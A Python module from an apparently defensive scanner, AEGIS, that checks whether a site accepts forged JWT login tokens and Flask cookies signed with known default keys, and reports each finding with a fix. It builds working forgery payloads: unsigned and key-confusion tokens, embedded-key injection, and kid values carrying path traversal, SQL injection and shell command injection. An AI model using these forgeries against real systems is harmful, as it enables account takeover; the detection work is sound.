"""Can a login token be forged? (advanced profile, GET requests only, own test account only)
AEGIS first finds an address that REALLY needs the token: it accepts the real one and refuses both a missing and a nonsense one. Then it sends copies of the test
account's own token with one thing wrong in each. An accepted copy is proof, a refused one is a good sign. Claims are never changed to another person's: the point is
proved by the signature alone."""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets
from urllib.parse import urlparse

from ..scope import ScopeError
from . import access, auth
from ..models import Finding
from ..models import Verification as V

HM = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
KEY_PAGES = ("/.well-known/jwks.json", "/jwks.json", "/.well-known/openid-configuration", "/public-key", "/oauth/jwks", "/api/jwks")


def b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def enc(d) -> str:
    return b64(json.dumps(d, separators=(",", ":")).encode())


# keys that products or their example files ship with; whoever knows the key can write themselves an administrator's session
SHIPPED_KEYS = ["\x02\x01thisismyscretkey\x01\x02\\e\\y\\y\\h", "\x02\x01thisismyscretkey\x01\x02\\\\e\\\\y\\\\y\\\\h", "CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET", "thisISaSECRET_1234", "YOUR_OWN_RANDOM_GENERATED_SECRET_KEY", "TEST_NON_DEV_SECRET",  # gitleaks:allow - publicly known default keys, used to warn about them
                "temporary_key", "secret_key", "SECRET_KEY", "super-secret-key", "super secret key", "supersecretkey", "your-secret-key", "your_secret_key", "changethis", "CHANGEME", "dev-secret-key", "flask-secret", "my-secret-key"]


def shipped_key(cookie: str) -> str:
    """The guessable key a Flask session cookie is signed with, or ''. Pure arithmetic on a cookie the site gave us: no request is sent."""
    body, _, sig = cookie.strip('"').rpartition(".")
    if body.count(".") not in (1, 2) or len(sig) not in (27, 43):
        return ""
    for w in SHIPPED_KEYS + access.WEAK_SECRETS:
        for alg in ("sha1", "sha256"):
            k = hmac.new(w.encode("latin-1"), b"cookie-session", alg).digest()
            if hmac.compare_digest(b64(hmac.new(k, body.encode("latin-1", "ignore"), alg).digest()), sig):
                return w
    return ""


def signed_cookies(aud, jar, who: str = "a visitor") -> None:
    for c in jar:
        key = shipped_key(c.value or "")
        rule = f"cookie:known-key:{c.name}"
        if not key or any(f.rule_id == rule for f in aud.findings):
            continue
        superset = "superset" in (aud.home.text[:300_000].lower() if getattr(aud, "home", None) is not None else "")
        shipped = "superset" if superset else ""
        aud.add(title=f"The session cookie '{c.name}' is signed with a publicly known key" + (" (Apache Superset, CVE-2023-27524)" if shipped else ""), category="session-management", severity="critical", url=aud.base + "/",
                evidence=f"The signature on the cookie given to {who} was recomputed with a key from a public list ({key[:2]!r}..., {len(key)} characters) and matches. No forged cookie was sent.", confidence="high", verification=V.CONFIRMED.value,
                rule_id=rule, cwe=["CWE-1188", "CWE-347"], cve=["CVE-2023-27524"] if shipped else [], impact="Anyone who knows the key can write a valid session for any user, an administrator included.",
                remediation="Set SECRET_KEY to a long random value (for example the output of `openssl rand -base64 42`), restart, and sign everybody out." + (" Update Apache Superset to 2.1.0 or later, which refuses to start with the shipped key." if shipped else ""))


def hs(hdr: dict, payload: str, key: bytes, alg="HS256") -> str:
    head = enc({**hdr, "alg": alg}) + "." + payload
    return head + "." + b64(hmac.new(key, head.encode(), HM[alg]).digest())


# ---- just enough RSA to sign with a throw-away key made for this one scan
def _prime(bits: int) -> int:
    while True:
        n = secrets.randbits(bits) | (3 << (bits - 2)) | 1
        if any(n % p == 0 for p in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53)) or n % 65537 == 1:
            continue
        d, r = n - 1, 0
        while d % 2 == 0:
            d, r = d // 2, r + 1
        for _ in range(12):
            x = pow(secrets.randbelow(n - 3) + 2, d, n)
            if x in (1, n - 1):
                continue
            for _ in range(r - 1):
                x = x * x % n
                if x == n - 1:
                    break
            else:
                break
        else:
            return n


def rsa_key(bits=2048):
    p, q = _prime(bits // 2), _prime(bits // 2)
    return p * q, pow(65537, -1, (p - 1) * (q - 1))


def _ib(n: int) -> bytes:
    return n.to_bytes((n.bit_length() + 7) // 8, "big")


def rs256(hdr: dict, payload: str, n: int, d: int) -> str:
    head = enc({**hdr, "alg": "RS256"}) + "." + payload
    t = bytes.fromhex("3031300d060960864801650304020105000420") + hashlib.sha256(head.encode()).digest()
    k = len(_ib(n))
    m = int.from_bytes(b"\x00\x01" + b"\xff" * (k - len(t) - 3) + b"\x00" + t, "big")
    return head + "." + b64(pow(m, d, n).to_bytes(k, "big"))


def jwk(n: int, kid: str) -> dict:
    return {"kty": "RSA", "use": "sig", "alg": "RS256", "kid": kid, "n": b64(_ib(n)), "e": "AQAB"}


def _der(tag: int, body: bytes) -> bytes:
    ln = len(body)
    return bytes([tag]) + (bytes([ln]) if ln < 128 else bytes([0x80 | len(_ib(ln))]) + _ib(ln)) + body


def key_forms(n: int, e: int) -> list[bytes]:
    """The byte strings a careless server might use as shared secret when it holds an RSA public key."""
    i = lambda v: _der(2, (b"\x00" if _ib(v)[0] & 0x80 else b"") + _ib(v))      # noqa: E731
    pkcs1 = _der(0x30, i(n) + i(e))
    spki = _der(0x30, bytes.fromhex("300d06092a864886f70d0101010500") + _der(3, b"\x00" + pkcs1))
    pem = lambda name, b: f"-----BEGIN {name}-----\n" + "\n".join(re.findall(".{1,64}", base64.b64encode(b).decode())) + f"\n-----END {name}-----"     # noqa: E731
    a, b = pem("PUBLIC KEY", spki), pem("RSA PUBLIC KEY", pkcs1)
    return [(a + "\n").encode(), a.encode(), (b + "\n").encode(), b.encode(), spki, pkcs1]


async def public_keys(aud) -> list[bytes]:
    out: list[bytes] = []
    aud._rsa_public = []                                     # (modulus, exponent) of the RSA keys found, for tokenlab
    urls = [aud.base + p for p in KEY_PAGES]
    for u in urls:
        r = await aud.get(u)
        if r is None or r.status_code != 200:
            continue
        if "-----BEGIN" in r.text[:200]:
            raw = r.content
            out += [raw, raw.strip()]
            try:
                der = base64.b64decode("".join(r.text.split("-----")[2].split()))
                out.append(der)
                if b"\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01" in der:
                    out.append(der[der.index(b"\x03\x82") + 5:] if b"\x03\x82" in der else der)
            except (ValueError, IndexError):
                pass
            continue
        try:
            d = r.json()
        except ValueError:
            continue
        ju = d.get("jwks_uri") if isinstance(d, dict) else None
        if isinstance(ju, str) and urlparse(ju).netloc == urlparse(aud.base).netloc and ju not in urls:
            urls.append(ju)
        for k in (d.get("keys") or []) if isinstance(d, dict) else []:
            try:
                if k.get("kty") == "RSA":
                    num = int.from_bytes(access._b64(k["n"]), "big"), int.from_bytes(access._b64(k["e"]), "big")
                    aud._rsa_public.append(num)
                    out += key_forms(*num)
            except (KeyError, ValueError, AttributeError):
                continue
    return list(dict.fromkeys(out))[:12]


def variants(token: str, pubs: list[bytes]) -> list[tuple[str, str, str]]:
    """(rule, plain description, forged token)"""
    hdr, _, sig = access.decode_jwt(token)
    head, payload, _ = token.split(".")
    alg = str(hdr.get("alg", ""))
    out = [("none-accepted", f"with 'alg' set to '{a}' and no signature", enc({**hdr, "alg": a}) + "." + payload + ".") for a in ("none", "None", "NONE", "nOnE")]
    out.append(("null-signature", "with the signature cut off", f"{head}.{payload}."))
    out += [("blank-secret", "signed with an empty secret", hs(hdr, payload, b"", a)) for a in ([alg] if alg in HM else ["HS256"])]
    for i, w in enumerate(access.WEAK_SECRETS):
        if alg in HM and hmac.new(w.encode(), f"{head}.{payload}".encode(), HM[alg]).digest() == access._b64(sig):
            out.append(("weak-secret-forged", f"signed again by AEGIS with a guessed secret (number {i + 1} of its short list)", hs({**hdr, "aeg": 1}, payload, w.encode(), alg)))
    out.append(("psychic", "with an all-zero ECDSA signature (CVE-2022-21449)", enc({**hdr, "alg": "ES256"}) + "." + payload + "." + b64(b"\x00" * 64)))
    out += [("key-confusion", "signed as HS256 with the server's PUBLIC key as the secret", hs(hdr, payload, k)) for k in pubs]
    n, d = rsa_key()
    out.append(("jwk-injection", "signed with AEGIS' own key, which was simply enclosed in the token header", rs256({**hdr, "kid": "aegis", "jwk": jwk(n, "aegis")}, payload, n, d)))
    up = "../" * 9
    out += [("kid-traversal", "whose key name (kid) points at the empty file /dev/null", hs({**hdr, "kid": k}, payload, b"")) for k in (up + "dev/null", "/dev/null", up + "dev/null\x00")]
    mk = secrets.token_hex(8)
    for q in ("'", '"'):
        out += [("kid-sqli", "whose key name (kid) contains a database command that supplies AEGIS' own key", hs({**hdr, "kid": f"aeg{q} UNION SELECT {q}{mk}{q}-- -"}, payload, mk.encode()))]
    out += [("kid-command", "whose key name (kid) contains a harmless 'echo' command that supplies AEGIS' own key", hs({**hdr, "kid": f"aeg; echo {mk} #"}, payload, k)) for k in (mk.encode(), mk.encode() + b"\n")]
    return out


TITLE = {"none-accepted": "Server accepts an UNSIGNED login token", "null-signature": "Server accepts a login token whose signature was removed", "not-verified": "Server does not check the signature of login tokens",
         "blank-secret": "Login tokens can be forged with an empty secret", "weak-secret-forged": "Login tokens can be forged: the signing secret is guessable", "psychic": "Server accepts an all-zero token signature (CVE-2022-21449)",
         "key-confusion": "Login tokens can be forged with the server's public key (algorithm confusion)", "jwk-injection": "Server trusts a key enclosed in the login token itself (CVE-2018-0114)",
         "kid-traversal": "The key name in a login token can point at any file", "kid-sqli": "The key name in a login token reaches a database query (SQL injection)", "kid-command": "The key name in a login token reaches a system command"}


def open_door(aud, label: str, url: str) -> list[Finding]:
    """The operator supplied a login token, yet nothing AEGIS reached asks for it. That can be intended, so a person has to judge it."""
    p = urlparse(url).path or "/"
    return [Finding(title=f"{p} answers the same with, without and with a nonsense login token", category="access-control", severity="medium", asset=aud.host, source="aegis-access", url=url, rule_id=f"access:token-ignored:{label}",
                    confidence="low", verification=V.NEEDS_MANUAL.value, cwe=["CWE-306"], evidence="A token was supplied for this test, but no address AEGIS reached refused a visitor without it.",
                    impact="If this data or function was meant to be private, everybody can use it.", remediation="Decide which addresses are public. Refuse every other request without a valid token (HTTP 401).")]


async def forge_tests(aud, label: str, s, res) -> tuple[list[Finding], str]:
    aud.g.require_profile("advanced")
    token = s.token or getattr(s.account, "bearer", "")
    if not token:
        return [], "no login token to test"
    try:
        jwt = bool(access.decode_jwt(token))
    except Exception:  # noqa: BLE001 - another kind of token: it cannot be forged this way, but whether anybody asks for it can still be seen
        jwt = False

    async def call(url, tok):
        async with auth._new_client({"Authorization": "Bearer " + tok} if tok else {}, verify=not aud.auth_cfg.allow_invalid_tls) as c:
            try:
                return await aud.get(url, client=c)
            except ScopeError:
                return None

    def ok(r):
        return r is not None and (access._body_ok(r) or r.status_code == 204)

    from . import tokenlab
    secret, disposable = getattr(aud.auth_cfg, "token_secret", ""), getattr(aud.auth_cfg, "write_approved", False) and (getattr(aud.auth_cfg, "manifest", None) or {}).get("disposable") is True
    first: list[Finding] = []
    if jwt and secret and disposable:
        async def post(url, tok, body):
            async with auth._new_client({"Authorization": "Bearer " + tok} if tok else {}, verify=not aud.auth_cfg.allow_invalid_tls) as c:
                try:
                    return await aud.get(url, client=c, method="POST", json=body, max_redirects=0)
                except ScopeError:
                    return None
        first = await tokenlab.scope_test(aud, label, token, secret, post)

    vu = aud.auth_cfg.verify_url
    cand = [vu if vu.startswith("http") else aud.base + "/" + vu.lstrip("/")] if vu else []
    apis = sorted((u for u in res.api_urls if "/socket.io" not in u), key=lambda u: not re.search(r"/(rest|api|identity|workshop|v\d|me|account|profile|user)\b", urlparse(u).path))
    cand += apis[:12] + [aud.base + p for p in ("/rest/user/whoami", "/api/me", "/api/v1/me", "/identity/api/v2/user/dashboard", "/api/user", "/api/users/me", "/me")] + [aud.base + "/"]
    head, payload, sig = token.split(".") if jwt else ("", "", "")
    mid = len(sig) // 2
    damaged = f"{head}.{payload}.{sig[:mid - 4]}{'AAAAAAAA' if sig[mid - 4:mid + 4] != 'AAAAAAAA' else 'BBBBBBBB'}{sig[mid + 4:]}"
    nonsense = "aegis.not.a-token"
    open_to_all = ""
    for url in dict.fromkeys(cand):
        if not ok(await call(url, token)):
            continue
        if ok(await call(url, "")) or ok(await call(url, nonsense)):
            open_to_all = open_to_all or url
            continue                                         # not reachable with the token, or it does not need one: nothing can be judged here
        first += [tokenlab.finding(aud, "foreign-accepted", label, url, "The operator supplied a token that the login provider issued for another service; this address answered normally to it, while it refuses a missing and a nonsense token.")
                  for t in getattr(aud.auth_cfg, "foreign_tokens", [])[:3] if t and ok(await call(url, t))][:1]
        if not jwt and token.count(".") == 4:
            fs, note = await tokenlab.encrypted(aud, label, url, token, call, ok)
            return first + fs, note
        if not jwt:
            return first, "the token is asked for, but it is not a JWT: nothing to forge"
        tests = [("not-verified", "with a damaged signature", damaged)] + variants(token, await public_keys(aud))
        hits: dict = {}
        for rule, how, tok in tests:
            if rule in hits or (rule == "kid-traversal" and "blank-secret" in hits) or not ok(await call(url, tok)):
                continue
            hits[rule] = how
            if rule == "not-verified":
                break                                        # any signature will do, so the other copies would prove nothing more
        out = [Finding(title=f"{TITLE[r]} ({urlparse(url).path or '/'})", category="session", severity="critical", asset=aud.host, source="aegis-access", url=url, rule_id=f"jwt:{r}:{label}", confidence="high",
                       verification=V.CONFIRMED.value, cwe=["CWE-347", "CWE-345"],
                       evidence=f"The address refuses a missing token and a nonsense token, but answered normally to a copy of the test account's token {how}. The token itself is not stored.",
                       impact="Anyone can make a login token for any user, including administrators.",
                       remediation="Check every token with one fixed, expected algorithm and a key that is chosen on the server, never by the token. Use a long random secret or an RSA/EC key, and update the JWT library.")
               for r, how in hits.items()]
        more = ""
        if "not-verified" not in hits:                       # otherwise everything is accepted and the deeper tests prove nothing
            for co in (tokenlab.run(aud, label, url, token, call, ok), *([tokenlab.signed_changes(aud, label, url, token, call, ok, secret)] if secret else [])):
                fs, note = await co
                out += fs
                more += "; " + note
        return first + out, f"{len(tests)} forged copies sent to {urlparse(url).path or '/'}, " + (f"ACCEPTED: {', '.join(hits)}" if hits else "all refused (good)") + more
    if first:
        return first, "permission test done; no address that clearly needs the token was found by GET, so forgeries were not tested"
    return open_door(aud, label, open_to_all) if open_to_all else [], "no address that clearly needs the token was found: test inconclusive"
